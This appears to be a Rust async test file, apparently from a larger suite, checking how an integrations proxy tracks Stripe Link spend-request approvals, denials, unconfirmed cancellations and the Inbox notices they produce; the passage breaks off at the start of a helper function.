#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_ask_the_record_did_not_take_is_said_to_the_thread() {
    let mut w = link_world("integrations-proxy-link-raise-fails").await;
    let id = "lsrq_902";
    let busy = AskBusy::when(&w, "r_ask", "1");
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    busy.over();
    assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (Some("not_asked"), None, None), "{ran}");
    assert_eq!(link_asks(&mut w, id), 0);
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    assert_eq!((ran["pill_auto_resume"].as_bool(), ran.get("pill_hold")), (Some(true), None), "the next call asks: {ran}");
}

/// A yes its own run printed that Link does not repeat is said to be none,
/// though nobody can be asked about what Link says now either.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_taken_back_to_a_wait_with_no_page_is_still_not_approved() {
    let mut w = link_world("integrations-proxy-link-yes-back").await;
    for (id, seen) in [("lsrq_907", json!({ "id": "lsrq_907", "status": "pending_approval", "amount": 2_500, "currency": "usd" })), ("lsrq_917", json!({ "id": "lsrq_917", "status": "requires_action" }))] {
        let ran = link_call_looked_into(&mut w, "retrieve", id, json!({ "id": id, "status": "approved" }), seen).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_ask_id")), (Some("not_approved"), None), "{ran}");
    }
}

/// Link let a request through and has not settled it (`submitted`), as the
/// thread's own call finds: it is followed on, and its ask is answered once it
/// is paid, with no other call or check.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_on_its_way_that_a_call_finds_is_followed_till_it_is_paid() {
    let mut w = link_world("integrations-proxy-link-submitted-followed").await;
    let id = "lsrq_750";
    let through = |status: &str| json!({ "id": id, "status": status, "amount": 2_500, "currency": "usd" });
    let (asked, look) = link_followed(&mut w, id).await;
    link_ran(&mut w, &look, &through("submitted")).await;
    let told = link_short_word(&mut w, id, &through("submitted"), &through("submitted")).await;
    assert_eq!((&told["pill_ask_id"], told["pill_auto_resume"].as_bool(), told.get("pill_hold")), (&asked["pill_ask_id"], Some(true), None), "{told}");
    assert_eq!(link_row(&mut w, "ask", &asked["pill_ask_id"])["state"], "open");
    let look = link_looks(&mut w, id, "followed on").await;
    link_ran(&mut w, &look, &through("succeeded")).await;
    let row = wait("the ask answered", QUICK, || Some(link_row(&mut w, "ask", &asked["pill_ask_id"])).filter(|row| row["state"] == "answered"));
    assert_eq!(row["parts"][0]["answer"]["value"]["kind"], "yes", "{row}");
    link_left_alone(&mut w, "it is over").await;
}

/// A request's lapse is its approval's: one on its way is followed past it, till
/// it is paid, whether a thread's call finds it so with nothing following it, or
/// the hub's own follow does, seconds before that lapse would end it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_on_its_way_is_followed_past_its_approvals_lapse() {
    let mut w = link_world("integrations-proxy-link-submitted-lapsed").await;
    let through = |id: &str, status: &str, lapse: i64| json!({ "id": id, "status": status, "amount": 2_500, "currency": "usd", "expires_at": lapse });
    let paid = |w: &mut World, asked: &Value| {
        let row = wait("the ask answered", QUICK, || Some(link_row(w, "ask", &asked["pill_ask_id"])).filter(|row| row["state"] == "answered"));
        assert_eq!(row["parts"][0]["answer"]["value"]["kind"], "yes", "{row}");
    };

    let id = "lsrq_903";
    let asked = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    link_left_alone(&mut w, "its watch ended").await;
    let lapse = now_ms() - 60_000;
    let ran = link_call(&mut w, "retrieve", id, through(id, "submitted", lapse)).await;
    assert_eq!((&ran["pill_ask_id"], ran["pill_auto_resume"].as_bool(), ran.get("pill_hold")), (&asked["pill_ask_id"], Some(true), None), "{ran}");
    for status in ["submitted", "succeeded"] {
        let look = link_looks(&mut w, id, "it was said to resume by itself").await;
        link_ran(&mut w, &look, &through(id, status, lapse)).await;
    }
    paid(&mut w, &asked);

    // Ten seconds left of its follow, and approved by then: three looks more
    // are past that.
    let id = "lsrq_913";
    let lapse = now_ms() - 20_000;
    let mut pending = link_pending(id, &json!(2_500), "usd");
    pending["expires_at"] = json!(lapse);
    let asked = link_call(&mut w, "retrieve", id, pending).await;
    assert_eq!(asked["pill_auto_resume"], true, "{asked}");
    for status in ["submitted", "submitted", "submitted", "succeeded"] {
        let look = link_looks(&mut w, id, "it was said to resume by itself").await;
        link_ran(&mut w, &look, &through(id, status, lapse)).await;
    }
    paid(&mut w, &asked);
    link_left_alone(&mut w, "it is over").await;
}

/// A no whose cancel Link did not answer (its machine away): the ask says that
/// is not confirmed, to be checked again, and never that Link let it through. A
/// yes held there before goes on saying why. No other thread asks again
/// meanwhile, and Link's word, once heard, takes its place.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_no_link_did_not_answer_is_said_on_its_ask_to_be_checked_again() {
    let mut w = link_world("integrations-proxy-link-no-unconfirmed").await;
    let notices = |w: &mut World| w.client.get("rows", json!({ "kind": "notice" })).as_array().unwrap().iter().filter(|r| r["row"]["key"].as_str().is_some_and(|key| key.starts_with("spend-not-cancelled:") || key.starts_with("spend-cancel-unconfirmed:"))).count();
    let unanswered = [Value::Null, Value::Null];
    let id = "lsrq_760";
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &ask, id, &unanswered).await;
    link_denied(&mut w, &ask, &action, Some("cancel_unconfirmed"), "open");
    assert_eq!(link_row(&mut w, "ask", &ask)["parts"][0]["spec"]["approval_status"], "pending_approval", "it only waited");
    assert_eq!(link_checked(&mut w, &ask, &unanswered).await, ("requires_action".to_owned(), false));
    link_denied(&mut w, &ask, &action, Some("cancel_unconfirmed"), "open");
    assert_eq!(notices(&mut w), 0, "nobody is told that Link approved it");

    // Another thread, later: their no holds there too.
    let first = link_second_thread(&mut w).await;
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    assert_eq!((ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (None, None), "{ran}");
    for call in ["cancel", "retrieve"] {
        assert_eq!(argv_of(&link_says(&mut w, &Value::Null).await), words(&["spend-request", call, id, "--format", "json"]));
    }
    assert_eq!(link_asks(&mut w, id), 1, "never asked again");
    w.thread = first;

    let approved = json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });
    assert_eq!(link_checked(&mut w, &ask, &[Value::Null, approved]).await, ("requires_action".to_owned(), false));
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    assert_eq!(notices(&mut w), 1);
    // Known by now to have gone through: no silence takes that back.
    assert_eq!(link_checked(&mut w, &ask, &unanswered).await, ("requires_action".to_owned(), false));
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");

    // Heard at once on the next check, and over.
    let id = "lsrq_761";
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &ask, id, &unanswered).await;
    link_denied(&mut w, &ask, &action, Some("cancel_unconfirmed"), "open");
    assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": id, "status": "canceled" })]).await, ("canceled".to_owned(), true));
    link_denied(&mut w, &ask, &action, None, "cancelled");
    assert_eq!(link_checked(&mut w, &ask, &[]).await, ("denied".to_owned(), true), "over, and nobody is asked");

    // Held for other terms before their no.
    let id = "lsrq_762";
    let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    assert_eq!(link_call(&mut w, "retrieve", id, json!({ "id": id, "status": "approved", "amount": 3_000, "currency": "usd" })).await["pill_hold"], "terms_changed");
    link_deny(&mut w, &ask, id, &unanswered).await;
    wait("what came of the no", QUICK, || link_row(&mut w, "outward_action", &action)["summary"].as_str().is_some_and(|s| s.contains("not confirmed as cancelled")).then_some(()));
    link_denied(&mut w, &ask, &action, Some("terms_changed"), "open");
}

/// The member says no while their own check is still on its way: Link's yes,
/// come after it, is written over neither the no nor its action, and is not
/// said to have settled anything. The ask keeps it for what comes of the no, and
/// the Inbox is told nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_no_said_while_link_is_asked_is_never_written_over() {
    let mut w = link_world("integrations-proxy-link-race").await;
    for (n, amount) in [2_500, 3_000].into_iter().enumerate() {
        let id = format!("lsrq_80{n}");
        let ran = link_call(&mut w, "retrieve", &id, link_pending(&id, &json!(2_500), "usd")).await;
        let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
        link_left_alone(&mut w, "its watch ended at its first look").await;
        let checked = link_check(&w, ask.as_str().unwrap());
        let asked = tokio::time::timeout(QUICK, w.studio.until("the check", order_of)).await.expect("the hub checks");
        assert_eq!(argv_of(&asked)[1], "retrieve");
        w.client.done("ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }));
        let cancel = tokio::time::timeout(QUICK, w.studio.until("the cancel", order_of)).await.expect("the no is carried out");
        assert_eq!(argv_of(&cancel)[1], "cancel");
        for (order, printed) in [(&asked, json!([{ "id": id, "status": "approved", "amount": amount, "currency": "usd" }])), (&cancel, json!([{ "id": id, "status": "canceled" }]))] {
            let ran = IntegrationRunOutput { exit_code: Some(0), stdout: printed.to_string(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
            w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
            if order.id == asked.id {
                // Before the cancel is answered, so only the check has spoken.
                tokio::time::sleep(Duration::from_millis(500)).await;
                let row = link_row(&mut w, "ask", &ask);
                let kept = if amount == 2_500 { "approved" } else { "requires_action" };
                assert_eq!((row["parts"][0]["spec"]["approval_status"].as_str(), row["parts"][0]["answer"]["value"]["kind"].as_str()), (Some(kept), Some("no")), "{row}");
                assert_eq!(link_after_no(&mut w, &ask).2, vec![], "{row}");
                assert_eq!(link_row(&mut w, "outward_action", &action)["status"], "open");
            }
        }
        let checked = checked.await.unwrap().expect("checked");
        assert_eq!((checked["output"]["approval_status"].as_str(), checked["output"]["settled"].as_bool()), (Some("requires_action"), Some(false)), "{checked}");
        link_denied(&mut w, &ask, &action, None, "cancelled");
    }
}

/// A yes held for an amount or a currency that cannot be read, with no watch
/// on it: the thread is told, the ask waits, its action is open with no
/// amount guessed, and a check settles nothing. The member's no then stands
/// whatever Link does: one Link let through all the same is never called
/// cancelled, on its action or its ask; once Link does cancel it, both say so.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_held_link_yes_waits_and_a_no_to_it_says_what_link_did() {
    let mut w = link_world("integrations-proxy-link-held").await;
    for (n, (amount, currency, why)) in [(json!("99.00"), json!("usd"), "amount_unreadable"), (json!(9_900), json!("\n"), "currency_unreadable")].into_iter().enumerate() {
        let id = format!("lsrq_40{n}");
        let ran = link_call(&mut w, "retrieve", &id, link_pending(&id, &json!(2_500), "usd")).await;
        let ask_id = ran["pill_ask_id"].clone();
        link_left_alone(&mut w, "its watch ended at its first look").await;

        let yes = json!([{ "id": id, "status": "approved", "amount": amount, "currency": currency }]).to_string();
        let ran = link_call(&mut w, "retrieve", &id, json!({ "id": id, "status": "approved", "amount": amount, "currency": currency })).await;
        assert_eq!((ran["pill_hold"].as_str(), ran.get("pill_auto_resume"), &ran["pill_ask_id"]), (Some(why), None, &ask_id), "{ran}");
        let held = |ask: &Value| {
            let spec = &ask["parts"][0]["spec"];
            assert_eq!((ask["state"].as_str(), ask["parts"][0]["answer"].is_null()), (Some("open"), true), "{ask}");
            assert_eq!((spec["approval_status"].as_str(), spec["next_action"]["kind"].as_str(), spec["amount"].as_i64()), (Some("requires_action"), Some(why), Some(2_500)), "{ask}");
        };
        held(&link_row(&mut w, "ask", &ask_id));
        let action = link_row(&mut w, "outward_action", &ran["pill_outward_id"]);
        assert!(action["status"] == "open" && !format!("{} {}", action["references"], action["summary"]).contains("99"), "no amount is guessed: {action}");
        link_left_alone(&mut w, "nothing polls a held yes").await;

        let checked = link_check(&w, ask_id.as_str().unwrap());
        w.studio_runs(&yes).await;
        let checked = checked.await.unwrap().expect("checked");
        assert_eq!((checked["output"]["approval_status"].as_str(), checked["output"]["settled"].as_bool()), (Some("requires_action"), Some(false)), "{checked}");
        held(&link_row(&mut w, "ask", &ask_id));

        // No, and Link does not take the cancel: it had let it through.
        let approved = json!({ "id": id, "status": "approved", "amount": amount, "currency": currency });
        let action = ran["pill_outward_id"].clone();
        link_deny(&mut w, &ask_id, &id, &[Value::Null, approved.clone()]).await;
        link_denied(&mut w, &ask_id, &action, Some("not_cancelled"), "open");
        let said = link_row(&mut w, "outward_action", &action);
        assert!(said["summary"].as_str().is_some_and(|s| s.contains("did not cancel it")), "never called cancelled: {said}");

        // Checked again: still not cancelled, and never said to be settled.
        assert_eq!(link_checked(&mut w, &ask_id, &[Value::Null, approved]).await, ("requires_action".to_owned(), false));
        link_denied(&mut w, &ask_id, &action, Some("not_cancelled"), "open");

        // Cancelled there now, and said so: found by the member's check, or
        // by the thread's own cancel.
        let over = json!({ "id": id, "status": "canceled" });
        if n == 0 {
            assert_eq!(link_checked(&mut w, &ask_id, &[over]).await, ("canceled".to_owned(), true));
        } else {
            let ran = link_call(&mut w, "cancel", &id, over).await;
            assert_eq!((&ran["pill_outward_id"], ran.get("pill_ask_id"), ran.get("pill_auto_resume")), (&action, None, None), "{ran}");
        }
        link_denied(&mut w, &ask_id, &action, None, "cancelled");
        // Settled now, and checked with nobody asked.
        assert_eq!(link_checked(&mut w, &ask_id, &[]).await, ("denied".to_owned(), true));
    }

    // An action called cancelled by a thread is no word of Link's: a check
    // asks Link all the same, and says what it says.
    let approved = |id: &str, amount: i64| json!({ "id": id, "status": "approved", "amount": amount, "currency": "usd" });
    let ran = link_call(&mut w, "retrieve", "lsrq_410", link_pending("lsrq_410", &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &ask, "lsrq_410", &[Value::Null, approved("lsrq_410", 2_500)]).await;
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    link_marked_cancelled(&mut w, &action).await;
    assert_eq!(link_checked(&mut w, &ask, &[Value::Null, approved("lsrq_410", 2_500)]).await, ("requires_action".to_owned(), false));
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    link_marked_cancelled(&mut w, &action).await;
    assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": "lsrq_410", "status": "canceled" })]).await, ("canceled".to_owned(), true));
    link_denied(&mut w, &ask, &action, None, "cancelled");

    // Nor before the member's no, on an ask that is held or only waits: the
    // no is carried out at Link, and one Link let through is said to be.
    for (id, held) in [("lsrq_411", true), ("lsrq_412", false)] {
        let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
        if held {
            assert_eq!(link_call(&mut w, "retrieve", id, approved(id, 3_000)).await["pill_hold"], "terms_changed");
        } else {
            link_left_alone(&mut w, "its watch ended at its first look").await;
        }
        link_marked_cancelled(&mut w, &action).await;
        link_deny(&mut w, &ask, id, &[Value::Null, approved(id, 3_000)]).await;
        link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
        // Asked for 25.00, approved for 30.00: the notice says each as what it
        // is.
        let key = format!("spend-not-cancelled:{}", ask.as_str().unwrap());
        let told = w.client.get("rows", json!({ "kind": "notice" })).as_array().unwrap().iter().map(|r| r["row"].clone()).find(|n| n["key"] == key.as_str()).expect("told");
        assert_eq!(told["text"], "Payment not cancelled in Link\n\n25.00 USD requested for Example Shop. You denied it, but Link approved 30.00 USD. Check the payment in Link.", "{told}");
        assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": id, "status": "canceled" })]).await, ("canceled".to_owned(), true));
        link_denied(&mut w, &ask, &action, None, "cancelled");
    }
}

/// A denied ask leaves the Inbox: a payment Link let through all the same is
/// told there in a notice, once however often it is checked, with Link's
/// page. It goes once Link says the request is cancelled. A no Link took at
/// once is told of nowhere.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_payment_that_was_not_cancelled_is_a_notice_until_it_is() {
    let mut w = link_world("integrations-proxy-link-notice").await;
    let notices = |w: &mut World| -> Vec<Value> {
        let rows = w.client.get("rows", json!({ "kind": "notice" }));
        rows.as_array().unwrap().iter().map(|r| r["row"].clone()).filter(|n| n["key"].as_str().is_some_and(|key| key.starts_with("spend-not-cancelled:"))).collect()
    };
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });

    let ran = link_call(&mut w, "retrieve", "lsrq_480", link_pending("lsrq_480", &json!(2_500), "usd")).await;
    let (taken, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &taken, "lsrq_480", &[json!({ "id": "lsrq_480", "status": "canceled" })]).await;
    link_denied(&mut w, &taken, &action, None, "cancelled");
    assert!(notices(&mut w).is_empty(), "cancelled as they said");

    let ran = link_call(&mut w, "retrieve", "lsrq_481", link_pending("lsrq_481", &json!(2_500), "usd")).await;
    let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &ask, "lsrq_481", &[Value::Null, approved("lsrq_481")]).await;
    link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
    let told = notices(&mut w);
    assert_eq!(told.len(), 1, "{told:?}");
    assert_eq!((told[0]["key"].as_str(), told[0]["for_member"].as_bool(), told[0]["past"].as_bool()), (Some(format!("spend-not-cancelled:{}", ask.as_str().unwrap()).as_str()), Some(true), Some(false)), "{told:?}");
    assert!(told[0]["text"].as_str().is_some_and(|text| text.starts_with("Payment not cancelled in Link\n")), "{told:?}");
    assert_eq!(told[0]["links"][0]["url"], "https://app.link.com/approve/lsrq_481", "{told:?}");

    assert_eq!(link_checked(&mut w, &ask, &[Value::Null, approved("lsrq_481")]).await, ("requires_action".to_owned(), false));
    assert_eq!(notices(&mut w).len(), 1, "said once");
    assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": "lsrq_481", "status": "canceled" })]).await, ("canceled".to_owned(), true));
    link_denied(&mut w, &ask, &action, None, "cancelled");
    assert!(notices(&mut w).iter().all(|n| n["past"] == true), "over: taken back");
}

/// A no whose cancel Link gives no word on, its run failing and the look after
/// it too, is said on the ask to be unconfirmed, for the member to check again.
/// Where Link had let the payment through by then, held for whatever reason or
/// on its way still, the Inbox says so in a notice, once; where the request only
/// waited, nothing is posted. It is over, or known not to be cancelled, as soon
/// as a check says so, and the last is never taken back for want of a word.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_request_whose_cancel_is_not_confirmed_says_so() {
    let mut w = link_world("integrations-proxy-link-unconfirmed").await;
    let notices = |w: &mut World, start: &str, ask: &Value| -> Vec<Value> {
        let key = format!("{start}:{}", ask.as_str().unwrap());
        let rows = w.client.get("rows", json!({ "kind": "notice" }));
        rows.as_array().unwrap().iter().map(|r| r["row"].clone()).filter(|n| n["key"] == key.as_str()).collect()
    };
    let step = |w: &mut World, ask: &Value| {
        let row = link_row(w, "ask", ask);
        let spec = &row["parts"][0]["spec"];
        (spec["approval_status"].clone(), spec["next_action"].clone())
    };
    let nothing = [Value::Null, Value::Null];
    for (id, yes, kind, says) in [
        ("lsrq_470", None, "cancel_unconfirmed", Value::Null),
        ("lsrq_471", Some(json!({ "status": "approved", "amount": 3_000, "currency": "usd" })), "terms_changed", json!("Link approved 30.00 USD.")),
        ("lsrq_472", Some(json!({ "status": "approved", "amount": "25.00", "currency": "usd" })), "amount_unreadable", Value::Null),
        ("lsrq_473", Some(json!({ "status": "submitted", "amount": 2_500, "currency": "usd" })), "cancel_unconfirmed", Value::Null),
    ] {
        let ran = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await;
        let (ask, action) = (ran["pill_ask_id"].clone(), ran["pill_outward_id"].clone());
        link_left_alone(&mut w, "its watch ended at its first look").await;
        let through = yes.is_some();
        if let Some(mut yes) = yes {
            yes["id"] = json!(id);
            yes["expires_at"] = json!(now_ms() - 60_000);
            // On its way still, it is followed past its lapse, till their no.
            let follows = yes["status"] == "submitted";
            assert_eq!(link_call(&mut w, "retrieve", id, yes).await["pill_auto_resume"] == true, follows, "{id}");
            if !follows {
                link_left_alone(&mut w, "nothing follows it").await;
            }
        }
        link_deny(&mut w, &ask, id, &nothing).await;
        wait("the cancel is said to be unconfirmed", QUICK, || (step(&mut w, &ask).1["resolution"] == "cancel_unconfirmed").then_some(()));
        link_denied(&mut w, &ask, &action, Some(kind), "open");
        let (status, next) = step(&mut w, &ask);
        assert_eq!((status.as_str(), &next["display_message"]), (Some(if through { "requires_action" } else { "pending_approval" }), &says), "{id}: {next}");
        let told = notices(&mut w, "spend-cancel-unconfirmed", &ask);
        assert_eq!(told.len(), usize::from(through), "{id}: {told:?}");
        if through {
            assert_eq!((told[0]["for_member"].as_bool(), told[0]["past"].as_bool(), told[0]["links"][0]["url"].as_str()), (Some(true), Some(false), Some(format!("https://app.link.com/approve/{id}").as_str())), "{told:?}");
            // Another sum is said only where it is known.
            let sum = if id == "lsrq_471" { "30.00 USD" } else { "a payment" };
            assert_eq!(told[0]["text"], format!("Cancellation not confirmed in Link\n\n25.00 USD requested for Example Shop. You denied it, but Link approved {sum}. Check the payment in Link."));
        }
        let says = if through { "approved at Link and not confirmed as cancelled there" } else { "not confirmed as cancelled at Link" };
        assert_eq!(link_row(&mut w, "outward_action", &action)["summary"], format!("Stripe Link spend request {id} denied in Inbox, {says}"));

        // Checked, with no word again: as it was, and told once.
        assert_eq!(link_checked(&mut w, &ask, &nothing).await, ("requires_action".to_owned(), false), "{id}");
        assert_eq!(step(&mut w, &ask), (status, next), "{id}");
        assert_eq!(notices(&mut w, "spend-cancel-unconfirmed", &ask).len(), told.len(), "{id}");

        if id == "lsrq_471" {
            // Known not to be cancelled, and no word after that takes it back.
            let yes = json!({ "id": id, "status": "approved", "amount": 3_000, "currency": "usd" });
            for printed in [[Value::Null, yes], nothing.clone()] {
                assert_eq!(link_checked(&mut w, &ask, &printed).await, ("requires_action".to_owned(), false));
                link_denied(&mut w, &ask, &action, Some("not_cancelled"), "open");
                let said = link_row(&mut w, "outward_action", &action);
                assert!(said["summary"].as_str().is_some_and(|s| s.contains("Link let it through and did not cancel it")), "nor on its action: {said}");
                assert_eq!(notices(&mut w, "spend-cancel-unconfirmed", &ask)[0]["past"], true, "the other says more");
                assert_eq!(notices(&mut w, "spend-not-cancelled", &ask).len(), 1);
            }
        }
        assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": id, "status": "canceled" })]).await, ("canceled".to_owned(), true), "{id}");
        link_denied(&mut w, &ask, &action, None, "cancelled");
        for start in ["spend-cancel-unconfirmed", "spend-not-cancelled"] {
            assert!(notices(&mut w, start, &ask).iter().all(|n| n["past"] == true), "{id}: over");
        }
    }
}

/// What an ask of a request says of it, and the notices kept of it: each one's
/// key, whether it is past, and the page it opens.
fn link_after_no(w: &mut World, ask: &Value) -> (Value, Value, Vec<(String, bool, Value)>) {
    let row = link_row(w, "ask", ask);
    let spec = &row["parts"][0]["spec"];
    let end = format!(":{}", ask.as_str().unwrap());
    let rows = w.client.get("rows", json!({ "kind": "notice" }));
    let told = rows.as_array().unwrap().iter().map(|r| &r["row"]).filter_map(|n| Some((n["key"].as_str()?.strip_suffix(&end)?.to_owned(), n["past"] == true, n["links"][0]["url"].clone())));
    (spec["approval_status"].clone(), spec["next_action"]["resolution"].clone(), told.collect())
}

/// The ask of request `id` comes to say that Link let it through and that its
/// cancel is not confirmed, and the Inbox does, once and with Link's page.
fn link_through_unconfirmed(w: &mut World, ask: &Value, id: &str) {
    let said = wait("said to be let through", QUICK, || Some(link_after_no(w, ask)).filter(|(status, next, _)| status == "requires_action" && next == "cancel_unconfirmed"));
    assert_eq!(said, (json!("requires_action"), json!("cancel_unconfirmed"), vec![("spend-cancel-unconfirmed".to_owned(), false, json!(format!("https://app.link.com/approve/{id}")))]), "{id}");
}

/// Link's yes found once the member said no to a request that only waited is
/// kept, whoever finds it, though its cancel and the look after it then say
/// nothing: a call after the no, one that overlaps it, or the cancel's own run.
/// The ask says it was let through, and the Inbox does, once.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_found_after_the_no_is_told_though_its_cancel_is_not_confirmed() {
    let mut w = link_world("integrations-proxy-link-yes-after-no").await;
    let nothing = [Value::Null, Value::Null];
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });

    // A call after it, once the no itself came to nothing.
    let id = "lsrq_490";
    let ask = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    link_deny(&mut w, &ask, id, &nothing).await;
    let said = wait("the cancel is said to be unconfirmed", QUICK, || Some(link_after_no(&mut w, &ask)).filter(|said| said.1 == "cancel_unconfirmed"));
    assert_eq!((said.0, said.2), (json!("pending_approval"), vec![]), "it only waited, as far as is known");
    assert_eq!(link_call(&mut w, "retrieve", id, approved(id)).await["pill_hold"], "denied_in_inbox");
    for said in &nothing {
        link_says(&mut w, said).await;
    }
    link_through_unconfirmed(&mut w, &ask, id);
    assert_eq!(link_checked(&mut w, &ask, &nothing).await, ("requires_action".to_owned(), false));
    link_through_unconfirmed(&mut w, &ask, id);
    assert_eq!(link_checked(&mut w, &ask, &[json!({ "id": id, "status": "canceled" })]).await, ("canceled".to_owned(), true));
    assert!(link_after_no(&mut w, &ask).2.iter().all(|(_, past, _)| *past), "over");

    // The cancel's own run, which ended well and printed a yes.
    for (id, status) in [("lsrq_491", "approved"), ("lsrq_492", "submitted")] {
        let ask = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
        link_left_alone(&mut w, "its watch ended at its first look").await;
        link_deny(&mut w, &ask, id, &[json!({ "id": id, "status": status, "amount": 2_500, "currency": "usd" }), Value::Null]).await;
        link_through_unconfirmed(&mut w, &ask, id);
    }

    // A call whose look at Link overlaps it, and brings the yes first.
    let id = "lsrq_493";
    let ask = link_call(&mut w, "retrieve", id, link_pending(id, &json!(2_500), "usd")).await["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let (looking, late, look) = link_late_behind_a_look(&mut w, id, &link_pending(id, &json!(2_500), "usd")).await;
    link_deny(&mut w, &ask, id, &nothing).await;
    link_ran(&mut w, &look, &approved(id)).await;
    let ran = link_results(&mut w, &mut HashMap::new(), &[&looking, &late]).await;
    assert_eq!(ran[0]["pill_hold"], "denied_in_inbox", "{ran:?}");
    for said in &nothing {
        link_says(&mut w, said).await;
    }
    link_through_unconfirmed(&mut w, &ask, id);
}

/// The same found by the hub's own look, on its way as the member said no. One
/// that ends after the no came to nothing corrects what was said of it. One that
/// ends before is kept on the ask for what comes of the no, and nothing is told
/// meanwhile: where Link then says it is cancelled, the Inbox never hears of it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_the_hub_finds_as_the_no_lands_is_told_only_if_its_cancel_is_not_confirmed() {
    let mut w = link_world("integrations-proxy-link-yes-as-no").await;
    let approved = |id: &str| json!({ "id": id, "status": "approved", "amount": 2_500, "currency": "usd" });

    let id = "lsrq_494";
    let (asked, look) = link_followed(&mut w, id).await;
    let ask = asked["pill_ask_id"].clone();
    link_deny(&mut w, &ask, id, &[Value::Null, Value::Null]).await;
    let said = wait("the cancel is said to be unconfirmed", QUICK, || Some(link_after_no(&mut w, &ask)).filter(|said| said.1 == "cancel_unconfirmed"));
    assert_eq!((said.0, said.2), (json!("pending_approval"), vec![]));
    link_ran(&mut w, &look, &approved(id)).await;
    link_through_unconfirmed(&mut w, &ask, id);

    for (id, over) in [("lsrq_495", false), ("lsrq_496", true)] {
        let (asked, look) = link_followed(&mut w, id).await;
        let ask = asked["pill_ask_id"].clone();
        link_deny(&mut w, &ask, id, &[Value::Null]).await;
        let after = link_looks(&mut w, id, "what the cancel came to").await;
        link_ran(&mut w, &look, &approved(id)).await;
        tokio::time::sleep(Duration::from_millis(500)).await;
        assert_eq!(link_after_no(&mut w, &ask), (json!("approved"), Value::Null, vec![]), "{id}: its ask keeps it, and nothing is told while the no is on its way");
        link_ran(&mut w, &after, &if over { json!({ "id": id, "status": "canceled" }) } else { Value::Null }).await;
        if over {
            link_denied(&mut w, &ask, &asked["pill_outward_id"], None, "cancelled");
            assert_eq!(link_after_no(&mut w, &ask).2, vec![], "cancelled as they said");
        } else {
            link_through_unconfirmed(&mut w, &ask, id);
        }
    }
}

/// The run `order` asked for failed at Link.
async fn link_failed(w: &mut World, order: &IntegrationOrder) {
    let ran = IntegrationRunOutput { exit_code: Some(1), stdout: String::new(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: "Error: Link is not there\n".into(), truncated: false, duration_ms: 9, live_view_url: None };
